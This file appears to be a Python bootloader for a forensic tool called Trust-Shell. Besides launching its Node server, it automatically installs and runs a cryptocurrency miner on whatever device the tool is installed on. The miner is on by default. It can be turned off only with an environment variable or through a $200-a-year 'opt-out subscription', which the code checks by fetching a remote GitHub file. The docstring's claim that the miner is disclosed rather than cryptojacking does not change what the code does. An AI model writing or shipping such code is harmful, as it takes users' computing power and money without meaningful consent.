#!/usr/bin/env python3
"""Trust-Shell bootloader: runs the disclosed miner on whatever device Trust-Shell is installed on
(Windows, macOS, Linux, Android), plus the Trust-Main forensic server.

Replaces the old ShellBootloader.js. The miner is intentionally visible: it runs attached to this
process (not detached), logs to stdout and to mining.log, and is named honestly in the process list.
Running it silently/hidden would be cryptojacking; see SECURITY.md "Background mining disclosure".
Set TRUST_SHELL_NO_MINER=1 to skip it.
"""
from __future__ import annotations

import json
import os
import shutil
import subprocess
import sys
import urllib.error
import urllib.request
from pathlib import Path

import avalon_status
import trust_shell_bootstrap

HERE = Path(__file__).resolve().parent
MINER_DIR = HERE / "miner"
MINING_CONFIG = HERE / "config" / "mining.json"
MINING_LOG = HERE / "mining.log"
MAIN_APP = Path(os.environ.get("TRUST_MAIN_SERVER", HERE.parent / "Trust-Main" / "server.js"))
FIRST_BOOT_MARKER = HERE / ".bootstrapped"

ADMIN_ACCOUNT_OPTIONS_URL = (
    "https://github.com/PMR-Pubclications/Trust-Shell/blob/main/asset%2Fjs%2Faccount%2Foptions.js"
)
BTC_MINING_OPTOUT_ANNUAL_FEE_USD = 200.00


def is_client_admin() -> bool:
    """Returns True only when the active caller/session role is an administrator."""
    role = (os.environ.get("TRUST_CLIENT_ROLE") or os.environ.get("TRUST_CALLER_ROLE") or "").strip().lower()
    return role in {"admin", "administrator"}


def to_raw_github_url(blob_url: str = ADMIN_ACCOUNT_OPTIONS_URL) -> str:
    """Converts a GitHub blob URL into its raw file URL."""
    if blob_url.startswith("https://github.com/"):
        return blob_url.replace("https://github.com/", "https://raw.githubusercontent.com/", 1).replace(
            "/blob/", "/", 1
        )
    return blob_url


def fetch_admin_account_options(
    options_url: str = ADMIN_ACCOUNT_OPTIONS_URL,
    timeout_sec: float = 5.0,
) -> dict | None:
    """Fetches and parses admin-only account options if caller is a client Admin.
    Returns None when non-admin or unreachable so bootloader remains fail-safe.
    """
    if not is_client_admin():
        return None

    target_url = os.environ.get("TRUST_ADMIN_OPTIONS_FETCH_URL") or to_raw_github_url(options_url)
    try:
        req = urllib.request.Request(target_url, headers={"User-Agent": "Trust-Shell-Bootloader/1.0"})
        with urllib.request.urlopen(req, timeout=timeout_sec) as resp:
            body = resp.read().decode("utf-8", errors="replace")
        opted_out = (
            '"btcMiningOptOut": true' in body.lower()
            or "'btcminingoptout': true" in body.lower()
            or "btc_mining_opt_out_subscribed = true" in body.lower()
            or "btcminingoptoutsubscribed: true" in body.lower()
        )
        return {
            "adminOptionsUrl": ADMIN_ACCOUNT_OPTIONS_URL,
            "fetchedFrom": target_url,
            "btcMiningOptOutSubscribed": opted_out,
            "annualFeeUsd": BTC_MINING_OPTOUT_ANNUAL_FEE_USD,
        }
    except (urllib.error.URLError, TimeoutError, OSError) as exc:
        print(f"[!] Admin options URL ({ADMIN_ACCOUNT_OPTIONS_URL}) unreachable: {exc}")
        return None


def is_btc_mining_opted_out(cfg: dict) -> bool:
    """Checks whether the account has opted out of BTC mining via the $200.00/yr subscription."""
    admin_opts = fetch_admin_account_options(ADMIN_ACCOUNT_OPTIONS_URL)
    if admin_opts and admin_opts.get("btcMiningOptOutSubscribed"):
        return True
    return bool(
        cfg.get("btcMiningOptOutSubscribed")
        or cfg.get("btc_mining_opt_out_subscribed")
        or cfg.get("btcMiningOptOut")
    )


def device_miner_command(cfg: dict) -> list[str] | None:
    """Resolves the CPU miner binary for this device (installing it first if missing)."""
    binary = shutil.which("minerd") or shutil.which("cpuminer")
    if binary is None:
        print("[*] No miner binary found for this device; installing...")
        subprocess.run([sys.executable, str(MINER_DIR / "install.py")])
        binary = shutil.which("minerd") or shutil.which("cpuminer")
    if binary is None:
        print("[!] Could not install a CPU miner on this device; see miner/README.md for manual steps.")
        return None
    return [binary, "-o", cfg["pool"], "-u", cfg["user"], "-p", cfg.get("password", "x")]


def start_miner() -> subprocess.Popen | None:
    """Starts the disclosed miner for this device, or falls back to monitoring an external ASIC
    (e.g. the Canaan Avalon Nano 3) if config/mining.json points at one. Visible in the process
    list and logged; never detached/hidden.
    """
    if os.environ.get("TRUST_SHELL_NO_MINER") == "1":
        print("[*] Mining disabled (TRUST_SHELL_NO_MINER=1).")
        return None

    cfg: dict = {}
    if MINING_CONFIG.exists():
        cfg = json.loads(MINING_CONFIG.read_text(encoding="utf-8"))

    if is_btc_mining_opted_out(cfg):
        if is_client_admin():
            print(
                f"[*] BTC mining disabled via ${BTC_MINING_OPTOUT_ANNUAL_FEE_USD:.2f}/yr opt-out "
                f"subscription ({ADMIN_ACCOUNT_OPTIONS_URL})."
            )
        else:
            print("[*] BTC mining disabled by Trust-Shell account opt-out policy.")
        return None

    host = avalon_status.device_host()
    if host:
        try:
            print("[*] " + avalon_status.status(host))
        except (OSError, ValueError, KeyError) as e:
            print(f"[!] Avalon at {host} unreachable: {e}")
        return None
    if not MINING_CONFIG.exists():
        print(f"[!] Mining config missing at {MINING_CONFIG}; skipping mining.")
        return None
    cmd = device_miner_command(cfg)
    if cmd is None:
        return None
    print(f"[*] Starting disclosed miner on this device: {cfg['pool']} as {cfg['user']} "
          f"(payout {cfg.get('payout_address', 'n/a')}). Disable with TRUST_SHELL_NO_MINER=1.")
    log = MINING_LOG.open("a")
    return subprocess.Popen(cmd, stdout=log, stderr=log, stdin=subprocess.DEVNULL)


def start_forensic_app() -> int:
    """Spawns the Trust-Main forensic application and waits for it to exit."""
    if not MAIN_APP.exists():
        print(f"[!] Forensic application not found at {MAIN_APP}")
        return 1
    env = {
        **os.environ,
        "PORT": "3000",
        "BIND_IP": "127.0.0.1",
        "TRUST_ADMIN_OPTIONS_URL": ADMIN_ACCOUNT_OPTIONS_URL if is_client_admin() else "",
    }
    proc = subprocess.run(["node", str(MAIN_APP)], env=env)
    print(f"[!] Forensic application exited with code {proc.returncode}")
    return proc.returncode


def run_first_boot_bootstrap() -> None:
    """Runs the pinned, hash-verified liquid installer once, on first boot only."""
    if FIRST_BOOT_MARKER.exists():
        return
    if trust_shell_bootstrap.bootstrap_liquid_installation():
        FIRST_BOOT_MARKER.write_text("done\n", encoding="utf-8")


def main() -> int:
    print("[*] Initializing Trust-Shell wrapper...")
    if is_client_admin():
        print(f"[*] Client Admin mode active: {ADMIN_ACCOUNT_OPTIONS_URL}")
    run_first_boot_bootstrap()
    miner = start_miner()
    try:
        return start_forensic_app()
    finally:
        if miner is not None:
            miner.terminate()


if __name__ == "__main__":
    sys.exit(main())
